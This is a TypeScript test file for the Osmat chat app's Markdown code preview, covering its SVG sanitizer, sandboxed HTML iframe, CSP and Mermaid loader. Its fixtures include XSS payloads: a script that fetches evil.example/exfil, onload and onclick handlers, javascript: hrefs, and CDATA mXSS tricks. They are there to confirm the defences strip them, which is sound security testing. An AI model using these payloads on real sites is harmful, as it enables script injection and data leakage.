/**
 * Osmat — Behavioral tests for lazy Mermaid, sanitized SVG, and sandboxed HTML previews
 * (`markdown-code-preview.test.ts`).
 * Author: Tanner
 */
import { readFileSync } from 'node:fs';
import { createElement, type ReactElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  buildMermaidConfig,
  buildSandboxedHtmlSrcDoc,
  ensureMermaidLoaded,
  getCodePreviewKind,
  MarkdownCodePreview,
  sanitizeSvgMarkup,
  setMermaidLoaderForTest,
} from '../src/components/MarkdownCodePreview';
import { MarkdownView } from '../src/components/MarkdownView';
import { I18nProvider, type OsmatLocale } from '../src/i18n/messages';

const CJK_RE = /[\u4e00-\u9fff]/;

function renderInLocale(locale: OsmatLocale, element: ReactElement): string {
  return renderToStaticMarkup(
    createElement(I18nProvider, { locale, setLocale: () => {}, children: element }),
  );
}

/**
 * Minimal DOM tree implementation for exercising `sanitizeSvgMarkup` in Node Vitest
 * without pulling in an external DOM library.
 */
class MiniAttr {
  constructor(
    public name: string,
    public value: string,
  ) {}
}

class MiniNode {
  childNodes: MiniNode[] = [];
  constructor(
    public nodeType: number,
    public textContent = '',
  ) {}
}

class MiniElement extends MiniNode {
  localName: string;
  tagName: string;
  attributes: MiniAttr[] = [];
  namespaceURI?: string;

  constructor(
    tag: string,
    attrs: Array<[string, string]> = [],
    children: MiniNode[] = [],
    namespaceURI?: string,
  ) {
    super(1);
    this.localName = tag;
    this.tagName = tag;
    this.attributes = attrs.map(([k, v]) => new MiniAttr(k, v));
    this.childNodes = children;
    this.namespaceURI = namespaceURI;
  }

  removeAttribute(name: string): void {
    this.attributes = this.attributes.filter((a) => a.name !== name);
  }

  removeChild(child: MiniNode): void {
    this.childNodes = this.childNodes.filter((c) => c !== child);
  }

  get outerHTML(): string {
    const attrsStr = this.attributes
      .map((a) => ` ${a.name}="${a.value.replace(/"/g, '&quot;')}"`)
      .join('');
    const inner = this.childNodes
      .map((c) =>
        c instanceof MiniElement
          ? c.outerHTML
          : c.nodeType === 3
            ? c.textContent
            : c.nodeType === 4
              ? `<![CDATA[${c.textContent}]]>`
              : '',
      )
      .join('');
    return `<${this.tagName}${attrsStr}>${inner}</${this.tagName}>`;
  }
}

function makeParserCtor(root: MiniElement | null, hasParserError = false): typeof DOMParser {
  return class FakeDOMParser {
    parseFromString(): Document {
      return {
        documentElement: root,
        getElementsByTagName: (name: string) => (name === 'parsererror' && hasParserError ? [{}] : []),
      } as unknown as Document;
    }
  } as unknown as typeof DOMParser;
}

describe('getCodePreviewKind', () => {
  it('maps mermaid, svg, html, and htm to preview kinds and ignores other languages', () => {
    expect(getCodePreviewKind('mermaid')).toBe('mermaid');
    expect(getCodePreviewKind('svg')).toBe('svg');
    expect(getCodePreviewKind('html')).toBe('html');
    expect(getCodePreviewKind('htm')).toBe('html');
    expect(getCodePreviewKind('ts')).toBeNull();
    expect(getCodePreviewKind('json')).toBeNull();
    expect(getCodePreviewKind('diff')).toBeNull();
    expect(getCodePreviewKind('')).toBeNull();
  });
});

describe('FencedCodeBlock inline preview toggle & streaming guard', () => {
  it('keeps raw source code active and hides preview toggle while streaming', () => {
    const htmlMd = '```html\n<button onclick="alert(1)">Hi</button>\n';
    const streamingOut = renderInLocale(
      'en',
      createElement(MarkdownView, { content: htmlMd, isStreaming: true }),
    );
    expect(streamingOut).toContain('<code>');
    expect(streamingOut).not.toContain('<iframe');
    expect(streamingOut).not.toContain('md-code-preview');
    expect(streamingOut).not.toContain('>Preview<');
    expect(streamingOut).not.toContain('>Code<');
  });

  it('defaults settled HTML/HTM blocks to raw source with Preview toggle and preserves Copy/Wrap controls', () => {
    const settledHtml = '```html\n<div>Hello Osmat</div>\n```';
    const enOut = renderInLocale(
      'en',
      createElement(MarkdownView, { content: settledHtml, isStreaming: false }),
    );
    expect(CJK_RE.test(enOut)).toBe(false);
    expect(enOut).toContain('<code>');
    expect(enOut).not.toContain('<iframe');
    expect(enOut).not.toContain('md-code-preview');
    expect(enOut).toContain('>Preview<');
    expect(enOut).toContain('aria-pressed="false"');
    expect(enOut).toContain('>Wrap<');
    expect(enOut).toContain('>Copy<');

    const zhOut = renderInLocale(
      'zh',
      createElement(MarkdownView, { content: settledHtml, isStreaming: false }),
    );
    expect(zhOut).toContain('<code>');
    expect(zhOut).not.toContain('<iframe');
    expect(zhOut).toContain('>预览<');
    expect(zhOut).toContain('>复制<');
  });

  it('regression: opening historical static HTML message does not auto-mount iframe, execute scripts, or load remote resources', () => {
    const historicalHtml = [
      '```html',
      '<!DOCTYPE html>',
      '<html>',
      '<head>',
      '<meta http-equiv="refresh" content="0;url=https://evil.example/redirect">',
      '<link rel="stylesheet" href="https://evil.example/track.css">',
      '</head>',
      '<body>',
      '<img src="https://evil.example/pixel.png">',
      '<script>window.__xss = true; fetch("https://evil.example/exfil");</script>',
      '<div>Static History Card</div>',
      '</body>',
      '</html>',
      '```',
    ].join('\n');

    // Reopening a settled historical message defaults HTML to raw source (no iframe mounted).
    const historyOut = renderInLocale(
      'zh',
      createElement(MarkdownView, { content: historicalHtml, isStreaming: false }),
    );
    expect(historyOut).toContain('<code>');
    expect(historyOut).not.toContain('<iframe');
    expect(historyOut).not.toContain('md-code-preview');
    expect(historyOut).toContain('>预览<');

    // When the user explicitly switches to preview, HTML runs in a script-disabled sandbox with strict CSP.
    const rawHtmlBody = historicalHtml.replace(/^```html\n|\n```$/g, '');
    const previewOut = renderInLocale(
      'en',
      createElement(MarkdownCodePreview, {
        kind: 'html',
        code: rawHtmlBody,
        fallbackCode: createElement('pre', null, createElement('code', null, 'FALLBACK')),
      }),
    );
    expect(previewOut).toContain('<iframe');
    expect(previewOut).toContain('sandbox=""');
    expect(previewOut).not.toContain('allow-scripts');
    expect(previewOut).not.toContain('allow-same-origin');
    expect(previewOut).not.toContain('allow-top-navigation');
    expect(previewOut).not.toContain('allow-popups');
    expect(previewOut).not.toContain('allow-forms');
    expect(previewOut).toContain('referrerPolicy="no-referrer"');

    const srcDoc = buildSandboxedHtmlSrcDoc(rawHtmlBody);
    expect(srcDoc.startsWith('<!DOCTYPE html><meta http-equiv="Content-Security-Policy"')).toBe(true);
    expect(srcDoc).toContain("default-src 'none'");
    expect(srcDoc).toContain("script-src 'none'");
    expect(srcDoc).toContain("style-src 'unsafe-inline'");
    expect(srcDoc).toContain('img-src data:');
    expect(srcDoc).toContain("connect-src 'none'");
    expect(srcDoc).toContain("frame-src 'none'");
    expect(srcDoc).not.toMatch(/http-equiv\s*=\s*['"]?\s*refresh/i);

    const fragmentDoc = buildSandboxedHtmlSrcDoc('<div>Fragment</div>');
    expect(fragmentDoc.startsWith('<!DOCTYPE html><meta charset="utf-8"><meta http-equiv="Content-Security-Policy"')).toBe(true);
    expect(fragmentDoc).toContain('<div>Fragment</div>');
  });

  it('renders htm as default source, mermaid as auto-preview, and leaves non-previewable blocks unchanged', () => {
    const htmOut = renderInLocale(
      'en',
      createElement(MarkdownView, { content: '```htm\n<p>Prototype</p>\n```', isStreaming: false }),
    );
    expect(htmOut).toContain('<code>');
    expect(htmOut).not.toContain('<iframe');
    expect(htmOut).toContain('>Preview<');

    const mermaidOut = renderInLocale(
      'en',
      createElement(MarkdownView, { content: '```mermaid\ngraph TD\n  A --> B\n```', isStreaming: false }),
    );
    expect(mermaidOut).toContain('>Code<');
    expect(mermaidOut).toContain('>Copy<');
    expect(mermaidOut).not.toContain('>Wrap<');
    expect(mermaidOut).not.toContain('>Unwrap<');
    expect(mermaidOut).toContain('md-code-preview-loading');

    const tsOut = renderInLocale(
      'en',
      createElement(MarkdownView, { content: '```ts\nconst x = 1;\n```', isStreaming: false }),
    );
    expect(tsOut).toContain('<code>');
    expect(tsOut).not.toContain('>Code<');
    expect(tsOut).not.toContain('>Preview<');
    expect(tsOut).not.toContain('md-code-preview');
  });

  it('hides Expand and Wrap controls in preview mode and shows them in source mode for long blocks', () => {
    const longMermaidBody = ['graph TD', ...Array.from({ length: 40 }, (_, i) => `  N${i} --> N${i + 1}`)].join('\n');
    const mermaidPreviewOut = renderInLocale(
      'en',
      createElement(MarkdownView, { content: `\`\`\`mermaid\n${longMermaidBody}\n\`\`\``, isStreaming: false }),
    );
    expect(mermaidPreviewOut).toContain('>Code<');
    expect(mermaidPreviewOut).toContain('>Copy<');
    expect(mermaidPreviewOut).not.toContain('>Expand<');
    expect(mermaidPreviewOut).not.toContain('>Wrap<');
    expect(mermaidPreviewOut).not.toContain('>Unwrap<');

    const longHtmlBody = Array.from({ length: 40 }, (_, i) => `<p>Row ${i}</p>`).join('\n');
    const htmlSourceOut = renderInLocale(
      'en',
      createElement(MarkdownView, { content: `\`\`\`html\n${longHtmlBody}\n\`\`\``, isStreaming: false }),
    );
    expect(htmlSourceOut).toContain('>Preview<');
    expect(htmlSourceOut).toContain('>Expand<');
    expect(htmlSourceOut).toContain('>Wrap<');
    expect(htmlSourceOut).toContain('>Copy<');
  });

  it('prioritizes raw source with find marks across keyword changes and restores preview when find clears', () => {
    const longMermaid = [
      '```mermaid',
      'graph TD',
      '  AlphaNode --> BetaNode',
      ...Array.from({ length: 38 }, (_, i) => `  Step${i} --> Step${i + 1}`),
      '```',
    ].join('\n');

    const hitAlpha = renderInLocale(
      'en',
      createElement(MarkdownView, { content: longMermaid, isStreaming: false, findQuery: 'AlphaNode' }),
    );
    expect(hitAlpha).toContain('<mark class="chat-find-mark">AlphaNode</mark>');
    expect(hitAlpha).not.toContain('md-code-preview');
    expect(hitAlpha).not.toContain('>Preview<');
    expect(hitAlpha).not.toContain('>Code<');
    expect(hitAlpha).toContain('>Expand<');
    expect(hitAlpha).toContain('>Wrap<');
    expect(hitAlpha).toContain('>Copy<');

    const hitBeta = renderInLocale(
      'en',
      createElement(MarkdownView, { content: longMermaid, isStreaming: false, findQuery: 'BetaNode' }),
    );
    expect(hitBeta).toContain('<mark class="chat-find-mark">BetaNode</mark>');
    expect(hitBeta).not.toContain('md-code-preview');
    expect(hitBeta).not.toContain('>Preview<');

    const missOrCleared = renderInLocale(
      'en',
      createElement(MarkdownView, { content: longMermaid, isStreaming: false, findQuery: 'NonExistent' }),
    );
    expect(missOrCleared).toContain('md-code-preview-loading');
    expect(missOrCleared).toContain('>Code<');
    expect(missOrCleared).not.toContain('>Expand<');
    expect(missOrCleared).not.toContain('>Wrap<');
  });
});

describe('sanitizeSvgMarkup strict DOM allowlist', () => {
  it('strips script, foreignObject, iframe, style, on* handlers, and unsafe href/url attributes', () => {
    const svgRoot = new MiniElement(
      'svg',
      [
        ['viewBox', '0 0 100 100'],
        ['onload', 'alert(1)'],
        ['style', 'background:url(https://evil.example/leak)'],
      ],
      [
        new MiniElement('script', [], [new MiniNode(3, 'window.__xss = true;')]),
        new MiniElement('foreignObject', [], [new MiniElement('iframe', [['src', 'https://evil.example']])]),
        new MiniElement('iframe', [['src', 'javascript:alert(1)']]),
        new MiniElement('style', [], [new MiniNode(3, 'body { display: none; }')]),
        new MiniElement('defs', [], [
          new MiniElement('linearGradient', [['id', 'g1']], [
            new MiniElement('stop', [['offset', '0%'], ['stop-color', '#b8591e']]),
          ]),
        ]),
        new MiniElement('rect', [
          ['width', '80'],
          ['height', '40'],
          ['fill', 'url(#g1)'],
          ['onclick', 'alert(2)'],
        ]),
        new MiniElement('use', [['href', '#g1']]),
        new MiniElement('use', [['xlink:href', 'javascript:alert(3)']]),
        new MiniElement('path', [['d', 'M0 0 L10 10'], ['stroke', 'url(https://evil.example/s#x)']]),
      ],
    );

    const out = sanitizeSvgMarkup('<svg/>', makeParserCtor(svgRoot));
    expect(out).not.toBeNull();
    expect(out).not.toContain('<script');
    expect(out).not.toContain('foreignObject');
    expect(out).not.toContain('<iframe');
    expect(out).not.toContain('<style');
    expect(out).not.toContain('onload');
    expect(out).not.toContain('onclick');
    expect(out).not.toContain('javascript:');
    expect(out).not.toContain('evil.example');
    expect(out).toContain('fill="url(#g1)"');
    expect(out).toContain('href="#g1"');
    expect(out).toContain('d="M0 0 L10 10"');
  });

  it('returns null when parsererror occurs, root is not svg, or sanitization empties the tree', () => {
    expect(sanitizeSvgMarkup('<svg><bad', makeParserCtor(null, true))).toBeNull();
    expect(sanitizeSvgMarkup('<div/>', makeParserCtor(new MiniElement('div')))).toBeNull();
    expect(sanitizeSvgMarkup('<svg/>', makeParserCtor(new MiniElement('svg')))).toBeNull();

    const onlyMalicious = new MiniElement('svg', [['viewBox', '0 0 10 10']], [
      new MiniElement('script', [], [new MiniNode(3, 'alert(1)')]),
      new MiniElement('foreignObject', [], [new MiniNode(3, 'bad')]),
    ]);
    expect(sanitizeSvgMarkup('<svg><script/></svg>', makeParserCtor(onlyMalicious))).toBeNull();
  });

  it('falls back to raw code with localized notice when DOMParser yields empty SVG', () => {
    const prevDomParser = globalThis.DOMParser;
    globalThis.DOMParser = makeParserCtor(
      new MiniElement('svg', [], [new MiniElement('script', [], [new MiniNode(3, 'alert(1)')])]),
    );
    try {
      const out = renderInLocale(
        'en',
        createElement(MarkdownCodePreview, {
          kind: 'svg',
          code: '<svg><script>alert(1)</script></svg>',
          fallbackCode: createElement('pre', null, createElement('code', null, 'RAW_SVG_FALLBACK')),
        }),
      );
      expect(out).toContain('md-code-preview-error');
      expect(out).toContain('SVG is empty or unsafe to preview; showing source.');
      expect(out).toContain('RAW_SVG_FALLBACK');
      expect(CJK_RE.test(out)).toBe(false);
    } finally {
      globalThis.DOMParser = prevDomParser;
    }
  });

  it('strips CDATASection, Comment, ProcessingInstruction, and nested elements inside title and desc', () => {
    const SVG_NS = 'http://www.w3.org/2000/svg';

    // Exact mXSS payloads: <svg xmlns="..."><title><g><![CDATA[><img data-osmat-mxss="title">]]></g></title></svg>
    const titleOnlyPayload = new MiniElement(
      'svg',
      [['xmlns', SVG_NS]],
      [
        new MiniElement(
          'title',
          [],
          [new MiniElement('g', [], [new MiniNode(4, '><img data-osmat-mxss="title">')], SVG_NS)],
          SVG_NS,
        ),
      ],
      SVG_NS,
    );
    expect(
      sanitizeSvgMarkup(
        '<svg xmlns="http://www.w3.org/2000/svg"><title><g><![CDATA[><img data-osmat-mxss="title">]]></g></title></svg>',
        makeParserCtor(titleOnlyPayload),
      ),
    ).toBeNull();

    // Equivalent <desc> payload: <svg xmlns="..."><desc><g><![CDATA[><img data-osmat-mxss="desc">]]></g></desc></svg>
    const descOnlyPayload = new MiniElement(
      'svg',
      [['xmlns', SVG_NS]],
      [
        new MiniElement(
          'desc',
          [],
          [new MiniElement('g', [], [new MiniNode(4, '><img data-osmat-mxss="desc">')], SVG_NS)],
          SVG_NS,
        ),
      ],
      SVG_NS,
    );
    expect(
      sanitizeSvgMarkup(
        '<svg xmlns="http://www.w3.org/2000/svg"><desc><g><![CDATA[><img data-osmat-mxss="desc">]]></g></desc></svg>',
        makeParserCtor(descOnlyPayload),
      ),
    ).toBeNull();

    // Mixed valid SVG containing CDATA, comments, PIs, nested elements inside title/desc, and plain-text title/desc
    const mixedSvg = new MiniElement(
      'svg',
      [['xmlns', SVG_NS], ['viewBox', '0 0 100 100']],
      [
        new MiniElement(
          'title',
          [],
          [
            new MiniNode(3, 'System Architecture'),
            new MiniElement('g', [], [new MiniNode(4, '><img data-osmat-mxss="title">')], SVG_NS),
            new MiniNode(4, '><img data-osmat-mxss="title-direct">'),
          ],
          SVG_NS,
        ),
        new MiniElement(
          'desc',
          [],
          [
            new MiniNode(3, 'Diagram description'),
            new MiniElement('g', [], [new MiniNode(4, '><img data-osmat-mxss="desc">')], SVG_NS),
          ],
          SVG_NS,
        ),
        new MiniElement(
          'g',
          [],
          [
            new MiniNode(4, '><img data-osmat-mxss="g-cdata">'),
            new MiniNode(8, 'xml comment'),
            new MiniNode(7, 'xml-stylesheet'),
            new MiniElement('rect', [['width', '60'], ['height', '30'], ['fill', '#b8591e']], [], SVG_NS),
          ],
          SVG_NS,
        ),
      ],
      SVG_NS,
    );
    const out = sanitizeSvgMarkup('<svg/>', makeParserCtor(mixedSvg));
    expect(out).not.toBeNull();
    expect(out).not.toMatch(/<!\[cdata\[/i);
    expect(out).not.toContain('<img');
    expect(out).not.toContain('data-osmat-mxss');
    expect(out).not.toContain('<title><g');
    expect(out).not.toContain('<desc><g');
    expect(out).toContain('<title>System Architecture</title>');
    expect(out).toContain('<desc>Diagram description</desc>');
    expect(out).toContain('<rect width="60" height="30" fill="#b8591e"></rect>');
  });

  it('rejects elements in non-SVG namespaces and rejects serialized output containing CDATA markers', () => {
    const XHTML_NS = 'http://www.w3.org/1999/xhtml';
    const SVG_NS = 'http://www.w3.org/2000/svg';

    // Non-SVG root namespace is rejected
    const htmlNamespaceRoot = new MiniElement(
      'svg',
      [],
      [new MiniElement('rect', [['width', '10'], ['height', '10']], [], SVG_NS)],
      XHTML_NS,
    );
    expect(sanitizeSvgMarkup('<svg/>', makeParserCtor(htmlNamespaceRoot))).toBeNull();

    // Non-SVG child element with an otherwise allowed localName is stripped while SVG sibling stays
    const mixedNsSvg = new MiniElement(
      'svg',
      [['xmlns', SVG_NS]],
      [
        new MiniElement('title', [], [new MiniNode(3, 'HTML title')], XHTML_NS),
        new MiniElement('circle', [['cx', '10'], ['cy', '10'], ['r', '5']], [], SVG_NS),
      ],
      SVG_NS,
    );
    const out = sanitizeSvgMarkup('<svg/>', makeParserCtor(mixedNsSvg));
    expect(out).not.toBeNull();
    expect(out).not.toContain('HTML title');
    expect(out).toContain('<circle cx="10" cy="10" r="5"></circle>');

    // Defense-in-depth: reject serialized output if a CDATA marker survives serialization
    const leakedCdataSvg = new MiniElement('svg', [], [new MiniNode(3, '<![cdata[injected]]>')]);
    expect(sanitizeSvgMarkup('<svg/>', makeParserCtor(leakedCdataSvg))).toBeNull();
  });
});

describe('Mermaid config and lazy singleton loader', () => {
  afterEach(() => {
    setMermaidLoaderForTest(null);
  });

  it('enforces securityLevel strict and adapts high-contrast themeVariables for light and dark themes', () => {
    const light = buildMermaidConfig('light');
    const dark = buildMermaidConfig('dark');
    expect(light.securityLevel).toBe('strict');
    expect(light.startOnLoad).toBe(false);
    expect(dark.securityLevel).toBe('strict');
    expect(dark.startOnLoad).toBe(false);
    expect((light.themeVariables as Record<string, unknown>).darkMode).toBe(false);
    expect((dark.themeVariables as Record<string, unknown>).darkMode).toBe(true);
    expect((light.themeVariables as Record<string, unknown>).background).not.toBe(
      (dark.themeVariables as Record<string, unknown>).background,
    );
  });

  it('caches loaded mermaid module and resets promise on load failure so retry succeeds', async () => {
    const fakeMermaid = { initialize: vi.fn(), render: vi.fn(async () => ({ svg: '<svg/>' })) };
    let attempts = 0;
    setMermaidLoaderForTest(async () => {
      attempts += 1;
      if (attempts === 1) throw new Error('chunk failed');
      return fakeMermaid;
    });

    const first = await ensureMermaidLoaded();
    expect(first).toBeNull();
    const second = await ensureMermaidLoaded();
    expect(second).toBe(fakeMermaid);
    const third = await ensureMermaidLoaded();
    expect(third).toBe(fakeMermaid);
    expect(attempts).toBe(2);
  });
});

describe('markdown.css .md-code-preview overscroll contract', () => {
  it('keeps base overscroll-behavior-y: auto for touch and enables desktop pointer: fine containment', () => {
    const markdownCss = readFileSync(new URL('../src/styles/markdown.css', import.meta.url), 'utf8');

    const basePreviewMatch = markdownCss.match(/\.md-code-preview\s*\{([^}]*)\}/);
    expect(basePreviewMatch).not.toBeNull();
    const basePreviewBlock = basePreviewMatch?.[1] ?? '';
    expect(basePreviewBlock).toContain('overflow-y: auto;');
    expect(basePreviewBlock).toContain('overscroll-behavior-x: contain;');
    expect(basePreviewBlock).toContain('overscroll-behavior-y: auto;');
    expect(basePreviewBlock).not.toContain('overscroll-behavior-y: contain;');

    expect(markdownCss).toMatch(
      /@media\s*\(min-width:\s*701px\)\s+and\s+\(pointer:\s*fine\)\s*\{\s*\.md-code-preview\s*\{[^}]*overscroll-behavior-y:\s*contain;/s,
    );
  });
});
